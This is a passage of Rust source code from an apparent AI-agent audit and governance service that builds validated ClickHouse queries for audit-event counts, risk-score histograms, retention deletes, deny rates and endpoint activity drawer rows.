            return Err(AgentumError::AuditQuery(format!(
                "invalid tenant_id format: {tenant_id}"
            )));
        }
        if !event_id.chars().all(|c| c.is_ascii_hexdigit() || c == '-') {
            return Err(AgentumError::AuditQuery(format!(
                "invalid event_id format: {event_id}"
            )));
        }
        let sql = format!(
            "SELECT ?fields FROM audit_events \
             WHERE event_id = '{event_id}' AND tenant_id = '{tenant_id}' LIMIT 1",
        );
        let mut rows = self
            .client
            .query(&sql)
            .fetch_all::<ClickHouseAuditRow>()
            .await
            .map_err(|e| AgentumError::AuditQuery(e.to_string()))?;
        match rows.pop() {
            None => Ok(None),
            Some(row) => Ok(Some(AuditEvent::try_from(row)?)),
        }
    }

    async fn count(
        &self,
        tenant_id: Option<&str>,
        agent_id: Option<&str>,
        event_type: Option<&str>,
        event_types: &[String],
        from: Option<DateTime<Utc>>,
        to: Option<DateTime<Utc>>,
        user_email: Option<&str>,
        user_trust: Option<&str>,
        resource_id: Option<&str>,
        tool: Option<&str>,
        tool_patterns: &[String],
        workspace_id: Option<&str>,
        project_id: Option<&str>,
        dim: &HashMap<String, String>,
        allowed_projects: &[String],
        decision_source: Option<&str>,
        turn_id: Option<&str>,
        agent_user_id: Option<&str>,
        session_id: Option<&str>,
        mcp_server_id: Option<&str>,
        user_tier: Option<&str>,
    ) -> Result<u64, AgentumError> {
        self.count_refined(
            tenant_id,
            agent_id,
            event_type,
            event_types,
            from,
            to,
            user_email,
            user_trust,
            resource_id,
            tool,
            tool_patterns,
            workspace_id,
            project_id,
            dim,
            allowed_projects,
            decision_source,
            turn_id,
            agent_user_id,
            session_id,
            mcp_server_id,
            user_tier,
            &AuditFeedRefine::default(),
        )
        .await
    }

    async fn count_refined(
        &self,
        tenant_id: Option<&str>,
        agent_id: Option<&str>,
        event_type: Option<&str>,
        event_types: &[String],
        from: Option<DateTime<Utc>>,
        to: Option<DateTime<Utc>>,
        user_email: Option<&str>,
        user_trust: Option<&str>,
        resource_id: Option<&str>,
        tool: Option<&str>,
        tool_patterns: &[String],
        workspace_id: Option<&str>,
        project_id: Option<&str>,
        dim: &HashMap<String, String>,
        allowed_projects: &[String],
        decision_source: Option<&str>,
        turn_id: Option<&str>,
        agent_user_id: Option<&str>,
        session_id: Option<&str>,
        mcp_server_id: Option<&str>,
        user_tier: Option<&str>,
        refine: &AuditFeedRefine,
    ) -> Result<u64, AgentumError> {
        // R99 — the WHERE is built by `ch_refined_conditions`, shared with
        // `query_timeline_refined` so the project pressure map counts exactly
        // the rows this `total` counts. Predicate order (and so bind order:
        // dim values, then the free-text value) is unchanged.
        let filter = AuditRefinedFilter {
            tenant_id,
            agent_id,
            event_type,
            event_types,
            from,
            to,
            user_email,
            user_trust,
            resource_id,
            tool,
            tool_patterns,
            workspace_id,
            project_id,
            dim: Some(dim),
            allowed_projects,
            decision_source,
            turn_id,
            agent_user_id,
            session_id,
            mcp_server_id,
            user_tier,
            refine: Some(refine),
        };
        let (dim_sorted, conditions, refine_text) = self.refined_where(&filter).await?;
        let where_clause = if conditions.is_empty() {
            String::new()
        } else {
            format!("WHERE {}", conditions.join(" AND "))
        };
        let sql = format!(
            "SELECT COUNT(*) FROM audit_events {where_clause}{}",
            ch_feed_refine_settings(refine)
        );
        let mut q = self.client.query(&sql);
        for (_, value) in &dim_sorted {
            q = q.bind(*value);
        }
        if let Some(ref text) = refine_text {
            q = q.bind(text.as_str());
        }
        let n: u64 = q
            .fetch_one::<u64>()
            .await
            .map_err(|e| AgentumError::AuditQuery(e.to_string()))?;
        Ok(n)
    }

    async fn count_user_activity(
        &self,
        tenant_id: &str,
        since: DateTime<Utc>,
    ) -> Result<Vec<UserActivityCount>, AgentumError> {
        // `tenant_id` is interpolated (the driver does not parameterize
        // predicates here) — UUID-shape guard mirrors the `count` /
        // `query` builders. `since` is bound as a unix timestamp via
        // `toDateTime`, so it is not an injection vector.
        if !tenant_id.chars().all(|c| c.is_ascii_hexdigit() || c == '-') {
            return Err(AgentumError::AuditQuery(format!(
                "invalid tenant_id format: {tenant_id}"
            )));
        }

        // Single windowed GROUP BY over `(agent_id, agent_user_id)`. The
        // event-type literals are the stable wire names (members of
        // `VALID_EVENT_TYPES`). `countIf` lets one scan produce both
        // counts. Rows with an empty `agent_user_id` are excluded — they
        // cannot map to a `user_activity_snapshots` row.
        //
        // `agent_user_id` is `Nullable(String)` in the schema, so the SELECT
        // projects it through `ifNull(...,'')` to yield a non-nullable
        // `String` the RowBinary `ActivityRow` deserializer can read. Without
        // this the deserializer desyncs on the Nullable null-flag byte and the
        // whole query fails with "not enough data / row type mismatch" — a
        // latent bug that stayed dormant only while nothing stamped
        // `agent_user_id` (the `!= ''` filter then returned zero rows).
        let sql = format!(
            "SELECT \
                agent_id, \
                ifNull(agent_user_id, '') AS agent_user_id, \
                countIf(event_type = 'llm_call') AS request_count, \
                countIf(event_type IN ('llm_tool_call_allowed','llm_tool_call_blocked','llm_tool_call_observed')) AS tool_call_count \
             FROM audit_events \
             WHERE tenant_id = '{tenant_id}' \
               AND ts >= toDateTime({}) \
               AND agent_user_id != '' \
             GROUP BY agent_id, agent_user_id",
            since.timestamp()
        );

        #[derive(clickhouse::Row, serde::Deserialize)]
        struct ActivityRow {
            agent_id: String,
            agent_user_id: String,
            request_count: u64,
            tool_call_count: u64,
        }

        let rows: Vec<ActivityRow> = self
            .client
            .query(&sql)
            .fetch_all::<ActivityRow>()
            .await
            .map_err(|e| AgentumError::AuditQuery(e.to_string()))?;

        Ok(rows
            .into_iter()
            .map(|r| UserActivityCount {
                agent_id: r.agent_id,
                agent_user_id: r.agent_user_id,
                request_count: r.request_count,
                tool_call_count: r.tool_call_count,
            })
            .collect())
    }

    async fn risk_score_histogram(
        &self,
        tenant_id: Option<&str>,
        agent_id: Option<&str>,
        from: Option<DateTime<Utc>>,
        to: Option<DateTime<Utc>>,
    ) -> Result<[u64; 10], AgentumError> {
        let mut conditions: Vec<String> = Vec::new();
        if let Some(tid) = tenant_id {
            if !tid.chars().all(|c| c.is_ascii_hexdigit() || c == '-') {
                return Err(AgentumError::AuditQuery(format!(
                    "invalid tenant_id format: {tid}"
                )));
            }
            conditions.push(format!("tenant_id = '{tid}'"));
        }
        if let Some(aid) = agent_id {
            if !aid.chars().all(|c| c.is_ascii_hexdigit() || c == '-') {
                return Err(AgentumError::AuditQuery(format!(
                    "invalid agent_id format: {aid}"
                )));
            }
            conditions.push(format!("agent_id = '{aid}'"));
        }
        if let Some(f) = from {
            conditions.push(format!("ts >= toDateTime({})", f.timestamp()));
        }
        if let Some(t) = to {
            conditions.push(format!("ts <= toDateTime({})", t.timestamp()));
        }
        let where_clause = if conditions.is_empty() {
            String::new()
        } else {
            format!("WHERE {}", conditions.join(" AND "))
        };
        // Bin into 10 deciles. `least(floor(...), 9)` collapses
        // risk_score == 1.0 (which would otherwise round up to bin 10)
        // back into the top bin so the result is always a clean
        // 0..=9 index — mirrors the client-side `(score * 10).min(9)`
        // used by the old fetch-and-bin path.
        let sql = format!(
            "SELECT \
                toUInt32(least(floor(risk_score * 10.0), 9.0)) AS bin, \
                count(*) AS c \
             FROM audit_events \
             {where_clause} \
             GROUP BY bin"
        );

        #[derive(clickhouse::Row, serde::Deserialize)]
        struct BinRow {
            bin: u32,
            c: u64,
        }

        let rows: Vec<BinRow> = self
            .client
            .query(&sql)
            .fetch_all::<BinRow>()
            .await
            .map_err(|e| AgentumError::AuditQuery(e.to_string()))?;

        let mut bins = [0u64; 10];
        for row in rows {
            let idx = (row.bin as usize).min(9);
            bins[idx] = row.c;
        }
        Ok(bins)
    }

    async fn delete_tenant_events_older_than(
        &self,
        tenant_id: &str,
        older_than: DateTime<Utc>,
    ) -> Result<(), AgentumError> {
        if !tenant_id.chars().all(|c| c.is_ascii_hexdigit() || c == '-') {
            return Err(AgentumError::AuditQuery(format!(
                "invalid tenant_id format: {tenant_id}"
            )));
        }
        // ClickHouse `ALTER TABLE ... DELETE` is asynchronous. Rows are
        // removed on the next merge; queries against the table continue
        // to see the rows until then. That's fine for retention: we
        // already committed the cold-tier export before issuing the
        // DELETE, so the commit guarantees survive any eventual-deletion
        // lag. If the cluster is under load and a merge is delayed, the
        // worst case is that a subsequent tick exports the same events
        // again — which is why cold file names carry a content hash
        // (see `retention::cold_filename`), making re-export idempotent.
        let sql = format!(
            "ALTER TABLE audit_events DELETE WHERE tenant_id = '{tenant_id}' \
             AND ts < toDateTime({})",
            older_than.timestamp(),
        );
        self.client
            .query(&sql)
            .execute()
            .await
            .map_err(|e| AgentumError::AuditQuery(e.to_string()))?;
        Ok(())
    }

    async fn tenant_event_count(&self, tenant_id: &str) -> Result<u64, AgentumError> {
        // Use positional ? parameter binding — no manual validation needed.
        // The ClickHouse HTTP client escapes the value at the driver level.
        let n: u64 = self
            .client
            .query("SELECT COUNT(*) FROM audit_events WHERE tenant_id = ?")
            .bind(tenant_id)
            .fetch_one::<u64>()
            .await
            .map_err(|e| AgentumError::AuditQuery(e.to_string()))?;
        Ok(n)
    }

    /// Governance scoring routes audit-derived
    /// counts through this method instead of `FROM audit_events` against
    /// the Postgres pool (where production audit data does NOT live).
    ///
    /// Implementation notes:
    ///   - Strings (`tenant_id`, `agent_id`, every `event_type`) flow
    ///     through `ch_string_safe()` before being inlined into the SQL
    ///     to defend against quote-breakout and backslash injection.
    ///     The existing ClickHouse query path uses the same approach
    ///     (`build_where_clause`), so this stays consistent.
    ///   - Time bounds use `toDateTime(<unix_ts>)`, matching the
    ///     `delete_tenant_events_older_than` shape — same column type,
    ///     same conversion function, no driver round-trips on a string.
    ///   - The OR-combination case (event-type list OR risk-score
    ///     threshold) is the only non-trivial predicate; the rest are
    ///     simple AND chains.
    async fn count_governance_events(
        &self,
        filter: &GovernanceCountFilter<'_>,
    ) -> Result<u64, AgentumError> {
        // Validate every untrusted string up front. UUIDs and event-type
        // names are tightly constrained, so we can be strict. Bail with
        // AuditQuery rather than silently coercing.
        if !ch_string_safe(filter.tenant_id) {
            return Err(AgentumError::AuditQuery(format!(
                "invalid tenant_id format: {}",
                filter.tenant_id
            )));
        }
        if let Some(aid) = filter.agent_id {
            if !ch_string_safe(aid) {
                return Err(AgentumError::AuditQuery(format!(
                    "invalid agent_id format: {aid}"
                )));
            }
        }
        for ty in filter.event_types {
            if !ch_string_safe(ty) {
                return Err(AgentumError::AuditQuery(format!(
                    "invalid event_type format: {ty}"
                )));
            }
        }

        let mut conditions: Vec<String> = Vec::new();
        conditions.push(format!("tenant_id = '{}'", filter.tenant_id));
        if let Some(aid) = filter.agent_id {
            conditions.push(format!("agent_id = '{aid}'"));
        }
        conditions.push(format!("ts >= toDateTime({})", filter.start_ts.timestamp()));
        if let Some(end) = filter.end_ts {
            conditions.push(format!("ts <= toDateTime({})", end.timestamp()));
        }

        // event_type filter, possibly OR'd with risk_score.
        let event_type_clause = if filter.event_types.is_empty() {
            None
        } else {
            let in_list = filter
                .event_types
                .iter()
                .map(|t| format!("'{t}'"))
                .collect::<Vec<_>>()
                .join(", ");
            Some(format!("event_type IN ({in_list})"))
        };
        match (
            event_type_clause,
            filter.min_risk_score,
            filter.event_type_or_risk,
        ) {
            // Both present + OR mode: `(event_type IN (..) OR risk_score > x)`
            (Some(ec), Some(rs), true) => {
                conditions.push(format!("({ec} OR risk_score > {rs})"));
            }
            // Both present + AND mode: just push each.
            (Some(ec), Some(rs), false) => {
                conditions.push(ec);
                conditions.push(format!("risk_score > {rs}"));
            }
            (Some(ec), None, _) => conditions.push(ec),
            (None, Some(rs), _) => conditions.push(format!("risk_score > {rs}")),
            (None, None, _) => {}
        }

        if filter.require_policy_hash {
            conditions.push("policy_hash != ''".to_string());
        }

        // restrict_to_agent_ids: count ONLY agents in the supplied
        // allow-list. Used by audit-trail coverage to exclude ghost
        // and test-fixture agent_ids that aren't currently registered.
        // Validate each ID first so the in-list can't carry a quote
        // breakout. Empty slice → no filter (counted everything).
        if !filter.restrict_to_agent_ids.is_empty() {
            for aid in filter.restrict_to_agent_ids {
                if !ch_string_safe(aid) {
                    return Err(AgentumError::AuditQuery(format!(
                        "invalid agent_id in restrict_to_agent_ids: {aid}"
                    )));
                }
            }
            let in_list = filter
                .restrict_to_agent_ids
                .iter()
                .map(|a| format!("'{a}'"))
                .collect::<Vec<_>>()
                .join(", ");
            conditions.push(format!("agent_id IN ({in_list})"));
        }

        let where_clause = format!("WHERE {}", conditions.join(" AND "));
        let select_expr = if filter.distinct_agents {
            // ClickHouse: `uniqExact` is the exact-count DISTINCT
            // function. `COUNT(DISTINCT)` also works but the docs
            // recommend `uniqExact` for clarity + correctness on the
            // MergeTree engine.
            "uniqExact(agent_id)"
        } else {
            "COUNT(*)"
        };
        let sql = format!("SELECT {select_expr} FROM audit_events {where_clause}");
        let n: u64 = self
            .client
            .query(&sql)
            .fetch_one::<u64>()
            .await
            .map_err(|e| AgentumError::AuditQuery(e.to_string()))?;
        Ok(n)
    }

    /// ClickHouse override. Single round-trip
    /// `GROUP BY project_id` so the handler computes the workspace-wide
    /// total + per-project breakdown without a second query.
    ///
    /// See trait doc for the v1 definition of "chain break"
    /// (`event_type = 'audit_chain_break'` — the verifier that emits these
    /// rows ships later; the query returns 0 until then).
    async fn count_chain_breaks_in_window(
        &self,
        tenant_id: &str,
        workspace_id: &str,
        from: DateTime<Utc>,
        to: DateTime<Utc>,
    ) -> Result<(u64, std::collections::HashMap<String, u64>), AgentumError> {
        // Defence-in-depth — both inputs flow from the route layer's
        // `Uuid` extractors so they should already be well-formed, but the
        // ClickHouse query interpolates them inline (no parameter binding
        // on this CH client). Reject anything that isn't hex+dashes.
        if !ch_string_safe(tenant_id) {
            return Err(AgentumError::AuditQuery(format!(
                "invalid tenant_id format: {tenant_id}"
            )));
        }
        if !ch_string_safe(workspace_id) {
            return Err(AgentumError::AuditQuery(format!(
                "invalid workspace_id format: {workspace_id}"
            )));
        }

        // `project_id` is `Nullable(String)` in CH (historical rows have
        // NULL); `COALESCE` collapses the NULL bucket to an empty string
        // so the GROUP BY key is always a `String`. Rows with NULL
        // project_id contribute to the workspace-wide total but not to
        // any per-project bucket — the handler ignores the empty-string
        // bucket when building `has_audit_anomaly`.
        let sql = format!(
            "SELECT COALESCE(project_id, '') AS pid, COUNT(*) AS n \
             FROM audit_events \
             WHERE tenant_id = '{tenant_id}' \
               AND workspace_id = '{workspace_id}' \
               AND event_type = 'audit_chain_break' \
               AND ts >= toDateTime({}) \
               AND ts <= toDateTime({}) \
             GROUP BY pid",
            from.timestamp(),
            to.timestamp(),
        );

        let rows: Vec<(String, u64)> = self
            .client
            .query(&sql)
            .fetch_all::<(String, u64)>()
            .await
            .map_err(|e| AgentumError::AuditQuery(e.to_string()))?;

        let mut total: u64 = 0;
        let mut per_project: std::collections::HashMap<String, u64> =
            std::collections::HashMap::new();
        for (pid, n) in rows {
            total = total.saturating_add(n);
            if !pid.is_empty() {
                per_project.insert(pid, n);
            }
        }
        Ok((total, per_project))
    }

    /// EV-BE workspace-posture (Task 2.2) ClickHouse impl. Single round-trip
    /// `GROUP BY device_id` over the last 24h of `endpoint_audit_events`,
    /// computing `deny_rate = count(decision == 'deny') / count(decision_emitted)`
    /// per device.
    ///
    /// `payload` is the JSON-serialized `AuditEvent`; the discriminant
    /// for `DecisionEmitted` lives at `payload.kind.decision` (the
    /// outer `kind` field carries the serde-tagged inner `EventKind`,
    /// whose `type` tag is `"decision_emitted"` and whose `decision`
    /// child is one of `"allow" | "deny" | "transform"` — see
    /// `crates/agentum-audit/src/endpoint/event.rs:367-373`). The
    /// `kind` table column is `LowCardinality(String)` and carries the
    /// `EventKind::type` string ("decision_emitted") so we can filter
    /// on the typed column AND extract the decision from the JSON in
    /// one pass.
    ///
    /// `device_id` in the table is `UUID`; `toString` converts to the
    /// canonical hyphenated string the Postgres-side `DeviceHealthRow`
    /// expects (matches `devices.device_id TEXT`).
    async fn query_device_deny_rates_24h(
        &self,
        tenant_id: &str,
        workspace_id: &str,
    ) -> Result<std::collections::HashMap<String, f32>, AgentumError> {
        // Defence-in-depth: both inputs flow from the route layer's
        // Uuid extractors so they should already be well-formed, but we
        // bind them as UUIDs below and parsing surfaces malformed
        // inputs as a typed 4xx (`AuditQuery`) rather than a
        // mid-query ClickHouse error.
        let tenant_uuid = uuid::Uuid::parse_str(tenant_id).map_err(|_| {
            AgentumError::AuditQuery(format!("invalid tenant_id format: {tenant_id}"))
        })?;
        let workspace_uuid = uuid::Uuid::parse_str(workspace_id).map_err(|_| {
            AgentumError::AuditQuery(format!("invalid workspace_id format: {workspace_id}"))
        })?;

        // `tenant_id` is `UUID` and `workspace_id` is `Nullable(UUID)`
        // in `endpoint_audit_events` (see `ensure_endpoint_audit_schema`
        // at `:5157`). Both bind directly. `kind = 'decision_emitted'`
        // uses the typed LowCardinality column; the
        // `JSONExtractString(payload, 'kind', 'decision')` reads the
        // discriminator from the inner `EventKind` (serde
        // `tag = "type"`, `rename_all = "snake_case"` —
        // `crates/agentum-audit/src/endpoint/event.rs:23-39`).
        // `toFloat32(...)` is load-bearing: the bare division yields
        // `Nullable(Float64)`, but `DenyRateRow.deny_rate` decodes as
        // `Option<f32>` (Float32). clickhouse-rs RowBinary is width-strict —
        // an 8-byte Float64 read into a 4-byte f32 fails with "not enough
        // data, probably a row type mismatch", 500-ing the whole posture
        // route. This only surfaced once the window actually contained
        // `decision_emitted` rows (an empty result skips decode). Casting to
        // Float32 in SQL keeps the wire type matched to the struct.
        let sql = "SELECT \
                toString(device_id) AS device_id, \
                toFloat32( \
                    sumIf(1, JSONExtractString(payload, 'kind', 'decision') = 'deny') \
                    / nullIf(countIf(kind = 'decision_emitted'), 0) \
                ) AS deny_rate \
             FROM endpoint_audit_events \
             WHERE tenant_id = ? \
               AND workspace_id = ? \
               AND kind = 'decision_emitted' \
               AND occurred_at >= now() - INTERVAL 24 HOUR \
             GROUP BY device_id";

        // ClickHouse-rs's `Row` trait only auto-impls for plain tuples of
        // primitive types — `Option<f32>` (which the `nullIf` can return)
        // doesn't satisfy the `Row` bound on a 2-tuple. A `#[derive(Row,
        // Deserialize)]` struct mirrors the `BinRow` pattern in
        // `risk_score_histogram` above and lets us decode the Nullable
        // value directly.
        #[derive(clickhouse::Row, serde::Deserialize)]
        struct DenyRateRow {
            device_id: String,
            deny_rate: Option<f32>,
        }

        let rows: Vec<DenyRateRow> = self
            .client
            .query(sql)
            .bind(tenant_uuid)
            .bind(workspace_uuid)
            .fetch_all::<DenyRateRow>()
            .await
            .map_err(|e| AgentumError::AuditQuery(e.to_string()))?;

        // `nullIf(... , 0)` returns NULL when the denominator is zero —
        // skip those rows so callers' `unwrap_or(0.0)` default applies
        // uniformly. (In practice the WHERE-clause filters to
        // decision_emitted only, so the denominator is the same as the
        // group-by row count and is always > 0 per group; the
        // defensive skip is for ClickHouse-version drift on edge-case
        // GROUP BY semantics.)
        let mut out: std::collections::HashMap<String, f32> =
            std::collections::HashMap::with_capacity(rows.len());
        for row in rows {
            if let Some(rate) = row.deny_rate {
                out.insert(row.device_id, rate);
            }
        }
        Ok(out)
    }

    async fn query_customer_deny_rates(
        &self,
        tenant_id: &str,
        agent_id: &str,
        window_hours: u32,
        customer_col: Option<&str>,
    ) -> Result<std::collections::HashMap<String, f32>, AgentumError> {
        // SUC-UI-4a — mirror `query_device_deny_rates_24h` but group by the
        // customer dimension in `audit_events` instead of the device column,
        // and scope by `(tenant_id, agent_id)`. Interpolate a validated
        // tenant/agent (both hex-uuid shaped) and a validated `dim_*` column,
        // matching the `customer_governed_tiers` string-build pattern above
        // (the 0.11 client does not expand `?` inside `IN (...)`, and we build
        // dynamic column branches, so the whole predicate is interpolated with
        // per-token validation rather than bound).
        if !tenant_id.chars().all(|c| c.is_ascii_hexdigit() || c == '-') {
            return Err(AgentumError::AuditQuery(format!(
                "invalid tenant_id format: {tenant_id}"
            )));
        }
        if !agent_id.chars().all(|c| c.is_ascii_hexdigit() || c == '-') {
            return Err(AgentumError::AuditQuery(format!(
                "invalid agent_id format: {agent_id}"
            )));
        }
        // Clamp the window to a sane 1..=168h (7d) range; 0 would produce a
        // degenerate `INTERVAL 0 HOUR`.
        let window = window_hours.clamp(1, 168);

        // Declared customer-dimension column: valid only when it is a legal
        // `dim_*` identifier, differs from the legacy names, and is actually
        // materialised for this tenant. Same gate as `customer_governed_tiers`.
        let dynamic_col: Option<&str> = match customer_col {
            Some(c)
                if c != "dim_customer_id" && c != "dim_derived_customer" && ch_column_safe(c) =>
            {
                if self.column_type(c).await?.is_some() {
                    Some(c)
                } else {
                    None
                }
            }
            _ => None,
        };
        let has_customer_id = self.column_type("dim_customer_id").await?.is_some();
        let has_derived = self.column_type("dim_derived_customer").await?.is_some();
        if dynamic_col.is_none() && !has_customer_id && !has_derived {
            return Ok(std::collections::HashMap::new());
        }

        // One branch per materialised customer column; UNION ALL keeps it a
        // single round-trip. `toFloat32(...)` keeps the wire type matched to
        // `DenyRateRow.deny_rate: Option<f32>` (see `query_device_deny_rates_24h`
        // for why width matters). The deny predicate is the canonical
        // `outcome = 'blocked'` leaf (POSTURE_LANE_SELECT).
        let branch = |col: &str| -> String {
            format!(
                "SELECT toString({col}) AS scope_value, \
                        toFloat32( \
                            sumIf(1, outcome = 'blocked') / nullIf(count(), 0) \
                        ) AS deny_rate \
                 FROM audit_events \
                 WHERE tenant_id = '{tenant_id}' AND agent_id = '{agent_id}' \
                   AND {col} != '' \
                   AND ts >= now() - INTERVAL {window} HOUR \
                   AND {CH_NOT_SIMULATION} \
                 GROUP BY scope_value"
            )
        };
        let mut branches: Vec<String> = Vec::new();
        if let Some(dyn_col) = dynamic_col {
            branches.push(branch(dyn_col));
        }
        if has_customer_id {
            branches.push(branch("dim_customer_id"));
        }
        if has_derived {
            branches.push(branch("dim_derived_customer"));
        }
        let sql = branches.join(" UNION ALL ");

        #[derive(clickhouse::Row, serde::Deserialize)]
        struct CustomerDenyRateRow {
            scope_value: String,
            deny_rate: Option<f32>,
        }

        let rows: Vec<CustomerDenyRateRow> = self
            .client
            .query(&sql)
            .fetch_all::<CustomerDenyRateRow>()
            .await
            .map_err(|e| {
                AgentumError::AuditQuery(format!("clickhouse customer deny rates: {e}"))
            })?;

        // First non-empty rate per value wins (declared / customer_id branch is
        // ordered first), mirroring `customer_governed_tiers`'s `or_insert`.
        let mut out: std::collections::HashMap<String, f32> = std::collections::HashMap::new();
        for row in rows {
            if row.scope_value.is_empty() {
                continue;
            }
            if let Some(rate) = row.deny_rate {
                out.entry(row.scope_value).or_insert(rate);
            }
        }
        Ok(out)
    }

    /// EV-BE-ENDPOINT-ACTIVITY (Phase 4 Task 4.1) — project-scoped Activity
    /// drawer rows over `endpoint_audit_events`.
    ///
    /// Single round-trip; one `SELECT` with the tenant/workspace/project
    /// predicate followed by optional filters. SNI / verdict / kind /
    /// device filters use the dynamic-WHERE pattern (we build the predicate
    /// list at runtime); body of the search is value-bound to keep
    /// injection-safety squarely in the clickhouse-rs crate's hands.
    ///
    /// **Payload JSON paths.** Best effort against the
    /// `crates/agentum-audit/src/endpoint/event.rs` `EventKind` shapes.
    /// Where a path is not present on most variants (`payload.kind.sni`
    /// — only on `tls_passthrough_*` / `unintercepted_flow`),
    /// `JSONExtractString` returns `""` which we normalise to `None` in
    /// the Rust mapping. Per the Phase-4 spec these unknown-path fields
    /// are fail-safe (drawer just shows blank).
    async fn query_endpoint_activity(
        &self,
        filter: &EndpointActivityFilter,
    ) -> Result<Vec<EndpointActivityRow>, AgentumError> {
        // Bind tenant/workspace/project as typed UUIDs so the
        // `tenant_id = ?` / `workspace_id = ?` / `project_id = ?`
        // predicates line up with the table's UUID columns (the route
        // layer pre-validates these, but defence in depth).
        let tenant_uuid = uuid::Uuid::parse_str(&filter.tenant_id).map_err(|_| {
            AgentumError::AuditQuery(format!("invalid tenant_id format: {}", filter.tenant_id))
        })?;
        let workspace_uuid = uuid::Uuid::parse_str(&filter.workspace_id).map_err(|_| {
            AgentumError::AuditQuery(format!(
                "invalid workspace_id format: {}",
                filter.workspace_id
            ))
        })?;
        let project_uuid = uuid::Uuid::parse_str(&filter.project_id).map_err(|_| {
            AgentumError::AuditQuery(format!("invalid project_id format: {}", filter.project_id))
        })?;
        // device_id is `UUID` in the table — parse only when set.
        let device_uuid =
            match filter.device_id.as_deref() {
                Some(s) if !s.is_empty() => Some(uuid::Uuid::parse_str(s).map_err(|_| {
                    AgentumError::AuditQuery(format!("invalid device_id format: {s}"))
                })?),
                _ => None,
            };

        // Cap defence in depth — route also clamps.
        let limit = filter.limit.min(200) as i64;

        // Validate the SNI / verdict / kind allow-lists are injection-safe
        // BEFORE inlining into the SQL string. The clickhouse-rs `IN (?)`
        // tuple-binding shape varies by version and these are short
        // operator-supplied strings; inlining is straight-line readable
        // and the `ch_string_safe` predicate (single-quote-and-backslash-
        // free, no NUL) is the same allow-list every sibling endpoint
        // query uses (`build_endpoint_event_conditions`).
        let sni_in: Vec<String> = filter
            .sni_in
            .as_ref()
            .map(|v| v.iter().filter(|s| !s.is_empty()).cloned().collect())
            .unwrap_or_default();
        let verdict_in: Vec<String> = filter
            .verdict_in
            .as_ref()
            .map(|v| v.iter().filter(|s| !s.is_empty()).cloned().collect())
            .unwrap_or_default();
        let kind_in: Vec<String> = filter
            .kind_in
            .as_ref()
            .map(|v| v.iter().filter(|s| !s.is_empty()).cloned().collect())
            .unwrap_or_default();
        for s in sni_in.iter().chain(verdict_in.iter()).chain(kind_in.iter()) {
            if !ch_string_safe(s) {
                return Err(AgentumError::AuditQuery(format!(
                    "invalid activity filter value: {s}"
                )));
            }
        }

        // Phase 4.5 Task 4.5.1 — validate each event_id parses as a UUID
        // before inlining. Empty list (or absent) → no predicate.
        let event_id_in: Vec<uuid::Uuid> = parse_event_id_in(filter.event_id_in.as_deref())?;

        // Window — default to the past 24h on the store layer too in case a
        // caller forgets. The route always sets these but the store
        // contract is documented as "if None, no bound" — concretely we
        // bind a wide window. `DateTime64(6,'UTC')` accepts
        // `fromUnixTimestamp64Micro(...)` literals.
        let now_micros = Utc::now().timestamp_micros();
        let from_micros = filter
            .from_ts
            .map(|d| d.timestamp_micros())
            .unwrap_or(now_micros - 24 * 3600 * 1_000_000);
        let to_micros = filter
            .to_ts
            .map(|d| d.timestamp_micros())
            .unwrap_or(now_micros);

        // Build the dynamic WHERE clause. Tenant + workspace + project +
        // time are mandatory; device + SNI/verdict/kind allow-lists are
        // conditional. The `?` placeholders are positionally bound in the
        // same order they appear in the SQL.
        let mut conditions: Vec<String> = vec![
            "tenant_id = ?".to_string(),
            "workspace_id = ?".to_string(),
            "project_id = ?".to_string(),
        ];
        if device_uuid.is_some() {
            conditions.push("device_id = ?".to_string());
        }
        if !kind_in.is_empty() {
            let lits: Vec<String> = kind_in.iter().map(|s| format!("'{s}'")).collect();
            conditions.push(format!("kind IN ({})", lits.join(", ")));
        }
        if !verdict_in.is_empty() {
            let lits: Vec<String> = verdict_in.iter().map(|s| format!("'{s}'")).collect();
            conditions.push(format!(
                "JSONExtractString(payload, 'kind', 'decision') IN ({})",
                lits.join(", ")
            ));
        }
        if !sni_in.is_empty() {
            let lits: Vec<String> = sni_in.iter().map(|s| format!("'{s}'")).collect();
            // `payload.kind.sni` is the conventional JSON path on
            // `tls_passthrough_*` / `unintercepted_flow` variants; for
            // variants without an `sni` field this predicate yields no
            // matches, which is the right semantics for a filter.
            conditions.push(format!(
                "JSONExtractString(payload, 'kind', 'sni') IN ({})",
                lits.join(", ")
            ));
        }
        if let Some(clause) = build_event_id_in_clause(&event_id_in) {
            // UUIDs are pre-parsed; literal interpolation as
            // `toUUID('<uuid>')` keeps the bind count linear and lets the
            // server's UUID column index do the prune.
            conditions.push(clause);
        }
        conditions.push(format!(
            "occurred_at >= fromUnixTimestamp64Micro({from_micros})"
        ));
        conditions.push(format!(
            "occurred_at <= fromUnixTimestamp64Micro({to_micros})"
        ));

        let where_clause = format!("WHERE {}", conditions.join(" AND "));

        // SELECT list — typed columns first, then `JSONExtract*` on
        // `payload` for the drawer fields. `advice` ships as a JSON
        // string; we parse it Rust-side after decode so the wire shape
        // is `serde_json::Value`.
        let sql = format!(
            "SELECT \
                toString(event_id) AS event_id, \
                occurred_at AS ts, \
                toString(device_id) AS device_id, \
                kind, \
                JSONExtractString(payload, 'kind', 'sni') AS sni, \
                JSONExtractString(payload, 'kind', 'prompt_preview') AS prompt_preview, \
                JSONExtractString(payload, 'kind', 'decision') AS verdict, \
                JSONExtractString(payload, 'kind', 'process_path') AS process_path, \
                JSONExtractUInt(payload, 'kind', 'process_pid') AS process_pid, \
                JSONExtractUInt(payload, 'kind', 'process_uid') AS process_uid, \
                JSONExtractString(payload, 'kind', 'tier') AS tier, \
                JSONExtractString(payload, 'kind', 'policy_hash') AS policy_hash, \
                JSONExtractString(payload, 'kind', 'decision_source') AS decision_source, \
                JSONExtractRaw(payload, 'kind', 'advice') AS advice_raw \
             FROM endpoint_audit_events \
             {where_clause} \
             ORDER BY occurred_at DESC, event_id ASC \
             LIMIT {limit}"
        );

        // Wire row — mirrors the SELECT shape exactly. `event_id` /
        // `device_id` are textified by the SQL (toString) so they decode
        // as `String`. `ts` rides `DateTime64(6,'UTC')` which the
        // clickhouse-rs `chrono` feature surface decodes via the typed
        // adapter (matches the pattern in `EndpointAuditRowWire`).
        #[derive(clickhouse::Row, serde::Deserialize)]
        struct ActivityRowWire {
            event_id: String,
            // DateTime64(6) → i64 microseconds. We do the conversion in
            // Rust to avoid relying on the chrono adapter being on the
            // `clickhouse::Row` derive path (the rest of the crate's
            // DateTime fields all do this — see `EndpointAuditRowWire`).
            ts: i64,
            device_id: String,
            kind: String,
            sni: String,
            prompt_preview: String,
            verdict: String,
            process_path: String,
            process_pid: u64,
